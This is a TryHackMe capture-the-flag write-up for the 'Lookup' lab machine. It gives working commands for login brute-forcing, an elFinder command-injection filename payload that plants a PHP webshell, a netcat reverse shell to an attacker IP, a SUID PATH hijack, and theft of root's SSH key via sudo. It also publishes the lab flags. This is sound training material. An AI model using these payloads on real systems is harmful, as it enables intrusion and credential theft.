# Lookup

![13 Lookup](../assets/lookup.jpg)

- **Room:** https://tryhackme.com/room/lookup
- **Difficulty:** Medium
- **Type:** Boot-to-root — deployable lab machine (VM), no AttackBox required
- **Official description:** "Test your enumeration skills on this boot-to-root machine."

## Learning objectives

- Practise full-chain enumeration on a boot-to-root machine: port scanning, web recon, username enumeration and password brute-forcing
- Learn how a differential login error message leaks valid usernames, and how to turn that into a credential attack with `ffuf` and `rockyou.txt`
- Understand command injection in a web file manager — elFinder 2.1.47 (CVE-2019-9194) — and how a crafted filename becomes remote code execution
- Learn PATH hijacking: how a SUID binary that calls a command by its bare name can be tricked into running an attacker-controlled binary
- Learn how a sudo-allowed file-reading binary (`look`) becomes arbitrary file read as root, and how to turn that into a root shell via root's SSH private key

## Tools used

`nmap`, `ffuf`, `hydra`, `msfconsole` (Metasploit module `exploit/unix/webapp/elfinder_php_connector_exiftran_cmd_injection`), `netcat`, `ssh`, `sudo`, `look`, plus a hex-encoded PHP webshell and a small shell script for the PATH hijack. Target hostnames are `lookup.thm` and `files.lookup.thm`, mapped in `/etc/hosts`.

## Diagrams

### The attack chain — from login form to root

```mermaid
flowchart LR
    A[Login form\nusername enumeration] --> B[ffuf brute-force\njose:password123]
    B --> C[files.lookup.thm\nelFinder 2.1.47]
    C --> D[CVE-2019-9194\ncommand injection]
    D --> E[Shell as www-data]
    E --> F[SUID binary /usr/sbin/pwm\nPATH hijack]
    F --> G[SSH as think\nuser flag]
    G --> H[sudo look\nread root's id_rsa]
    H --> I[SSH as root\nroot flag]
```

*Diagram: every step hands its output to the next — enumerated usernames feed the brute-force, the web shell feeds the SUID abuse, and the stolen SSH key is the final step to root. Diagram created for this writeup.*

### PATH hijacking the SUID binary `pwm`

```mermaid
flowchart TD
    A["/usr/sbin/pwm runs 'id'\nby bare name, no absolute path"] --> B["Linux searches PATH\nleft to right for 'id'"]
    B --> C["Attacker puts /tmp first:\nexport PATH=/tmp:$PATH"]
    C --> D["/tmp/id is a fake script\nprints uid=33(think)"]
    D --> E["pwm extracts username 'think'\nreads /home/think/.passwords"]
```

*Diagram: the SUID binary trusts the environment's PATH, so a fake `id` in a world-writable directory decides which user's password list gets printed. Diagram created for this writeup.*

## Methodology

### 1. Reconnaissance — two open ports and a redirect

Start with a full port scan against the deployed machine's IP (the IP changes every deployment — use the one shown on the room page):

```bash
nmap -T4 -n -sC -sV -Pn -p- <target-ip>
```

Only two ports are open:

- **22/tcp** — SSH, OpenSSH 8.2p1 (Ubuntu)
- **80/tcp** — HTTP, Apache 2.4.41, which redirects to `http://lookup.thm`

Because the site uses name-based virtual hosting, add the hostname to `/etc/hosts` or the browser cannot resolve it:

```bash
echo "<target-ip> lookup.thm" | sudo tee -a /etc/hosts
```

Visiting `http://lookup.thm` shows a simple login form. Directory brute-forcing (`dirb`, `ffuf`) finds nothing useful — the login form itself is the way in.

### 2. Username enumeration — the login form talks too much

Testing the form with random credentials returns `wrong username or password`, but trying a known-common username changes the message:

- `test:test` → `wrong username or password`
- `admin:<anything>` → `wrong password`

The application confirms the username exists and only the password is wrong. That differential error message is a username-enumeration vulnerability. Enumerate valid users with `ffuf` against the SecLists names list, filtering out the 74-byte "wrong username" responses:

```bash
ffuf -u 'http://lookup.thm/login.php' -H 'Content-Type: application/x-www-form-urlencoded' -X POST -d 'username=FUZZ&password=<redacted>' -w /usr/share/seclists/Usernames/Names/names.txt -mc all -ic -fs 74 -t 100
```

Two valid usernames come back: `admin` and `jose`. Brute-force `jose`'s password with `ffuf` against `rockyou.txt`, filtering out the 62-byte "wrong password" responses:

```bash
ffuf -u 'http://lookup.thm/login.php' -H 'Content-Type: application/x-www-form-urlencoded' -X POST -d 'username=jose&password=<redacted>' -w /usr/share/wordlists/rockyou.txt -mc all -ic -fs 62 -t 100
```

The password is `password123`, so the working credentials are `jose:password123`.

### 3. A second virtual host — elFinder

Logging in as `jose` redirects to `http://files.lookup.thm/`, which again fails to resolve until it is added to `/etc/hosts`:

```bash
echo "<target-ip> files.lookup.thm" | sudo tee -a /etc/hosts
```

The subdomain serves **elFinder**, a web file manager. Clicking "About this software" reveals version **2.1.47**. That version has a known command injection vulnerability, **CVE-2019-9194**: elFinder's image-rotate feature passes the uploaded file's name to the `exiftran` utility without escaping it, so a filename containing shell command substitution gets executed.

### 4. Initial access — CVE-2019-9194 command injection

The exploit, step by step:

1. Upload a regular JPEG image to elFinder.
2. Rename it to a payload filename that uses `$(...)` command substitution — when elFinder builds the `exiftran` command, the shell runs the injected command first. The payload writes a PHP webshell, hex-encoded to avoid special characters:
   ```bash
   echo '<?php system($_GET["c"]); ?>' | xxd -p
   # 3c3f7068702073797374656d28245f4745545b2263225d293b203f3e0a
   ```
   Rename the uploaded image to:
   ```
   $(echo 3c3f7068702073797374656d28245f4745545b2263225d293b203f3e0a | xxd -r -p > shell.php).jpg
   ```
3. Right-click the image → Resize & Rotate → Rotate → Apply. The rotate fails (the `.jpg` no longer exists), but the payload has already run and `shell.php` now exists on the server.
4. Confirm code execution:
   ```bash
   curl -s 'http://files.lookup.thm/elFinder/php/shell.php?c=id'
   # uid=33(www-data) gid=33(www-data) groups=33(www-data)
   ```

The same vulnerability is also available as a Metasploit module, which automates the whole chain into a Meterpreter session:

```bash
msfconsole -q
use exploit/unix/webapp/elfinder_php_connector_exiftran_cmd_injection
set RHOSTS files.lookup.thm
set LHOST <your-ip>
run
```

Either way, you land a shell as `www-data`. Stabilise it with a reverse shell and a PTY:

```bash
# on the attacker machine
nc -lvnp 4444
# via the webshell
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc <your-ip> 4444 >/tmp/f
# in the shell
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
# Ctrl+Z, then: stty raw -echo; fg
```

### 5. Lateral movement — PATH-hijacking the SUID binary `pwm`

Looking for privilege-escalation paths, enumerate SUID binaries:

```bash
find / -perm -u=s -type f 2>/dev/null
```

One entry stands out — `/usr/sbin/pwm`, a custom binary that is not part of a stock Ubuntu install. Running it prints:

```
[!] Running 'id' command to extract the username and user ID (UID)
[!] ID: www-data
[-] File /home/www-data/.passwords not found
```

Reverse-engineering it (e.g. in Ghidra) shows what it does: it runs the `id` command via `popen("id", "r")` — by bare name, with no absolute path — extracts the username from the `uid=<number>(<username>)` output, then prints the contents of `/home/<username>/.passwords`. A `.passwords` file exists in `/home/think/` (owned by `root:think`, not readable by `www-data`), so if `pwm` can be made to think the current user is `think`, it will print think's password list.

The flaw: because `id` is called by bare name, Linux resolves it through the `PATH` environment variable, which the attacker controls. Plant a fake `id` in `/tmp` and put `/tmp` first in `PATH`:

```bash
echo -e '#!/bin/bash\necho "uid=33(think) gid=33(www-data) groups=33(www-data)"' > /tmp/id
chmod 777 /tmp/id
export PATH=/tmp:$PATH
/usr/sbin/pwm
```

Output:

```
[!] Running 'id' command to extract the username and user ID (UID)
[!] ID: think
jose1006
...
jose.2856171
```

Save the printed list to a file (`thinkPWs.txt`) on the attacker machine. Brute-force think's SSH password against it with Hydra:

```bash
hydra -l think -P thinkPWs.txt -V ssh://lookup.thm
```

Hydra finds a hit — think's SSH password is `josemario`. Log in:

```bash
ssh think@lookup.thm
```

**Answer — what is the user flag: `38375fb4dd8baa2b2039ac03d92b820e`**

The flag is in `/home/think/user.txt` (`cat ~/user.txt` as think).

### 6. Root — `sudo look` is arbitrary file read

Check what think can run with sudo:

```bash
sudo -l
# User think may run the following commands on lookup:
#     (ALL) /usr/bin/look
```

`look` prints lines from a file that begin with a given string — like a limited `grep`. Give it an empty string and every line matches, so it prints the whole file: arbitrary file read as root. Instead of cracking root's password hash in `/etc/shadow`, read root's SSH private key:

```bash
sudo /usr/bin/look '' /root/.ssh/id_rsa
```

Save the key locally, set the permissions SSH requires, and log in as root:

```bash
chmod 600 id_rsa
ssh -i id_rsa root@lookup.thm
```

**Answer — what is the root flag: `5a285a9f257e45c68bb6c9f9f57d18e8`**

The flag is in `/root/root.txt` (`cat ~/root.txt` as root).

Note: an alternative root path works too — `sudo look` can read `/root/root.txt` directly, e.g. looping `for i in {1..9}; do sudo look $i /root/root.txt; done` to print each line by its first character. The SSH-key route is shown here because it gives a full interactive root shell.

## All Questions & Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | What is the user flag? | `38375fb4dd8baa2b2039ac03d92b820e` |
| 2 | What is the root flag? | `5a285a9f257e45c68bb6c9f9f57d18e8` |

Note on the answers: the official room page lists exactly these two questions. The flag values are published verbatim in one of the public walkthroughs consulted; the other walkthroughs redact the flags in their screenshots/text but confirm the same attack chain, and both flag files are 33 bytes (32 hex characters plus a newline), which matches the values above. Think's SSH password (`josemario`) is likewise confirmed by two walkthroughs — one gives it in full, the other shows it redacted as `jo*******`, which matches.

## Key takeaways

- Differential error messages are an information leak: "wrong password" vs "wrong username or password" handed over a valid username list for free, and the whole chain starts from that one leak.
- Weak passwords still fall fast: `jose:password123` came straight out of `rockyou.txt`. Enumeration plus a common-password list beats a login form with no rate limiting.
- Filenames are input too: elFinder passed an attacker-controlled filename to a shell command unescaped, turning an image rotate into remote code execution (CVE-2019-9194). Any place user input reaches a shell is a command-injection candidate.
- SUID binaries must never call external commands by bare name: `pwm` trusted `PATH`, so a fake `id` in `/tmp` decided which user's secrets it printed. Absolute paths (or clearing the environment) close this hole.
- A sudo rule that allows reading files is an arbitrary-read primitive: `look` with an empty search string dumps any file as root, and root's SSH private key turns that read into a full root shell. Grant sudo only for commands that cannot be turned into file reads or shells.

## Sources

- Official room: https://tryhackme.com/room/lookup
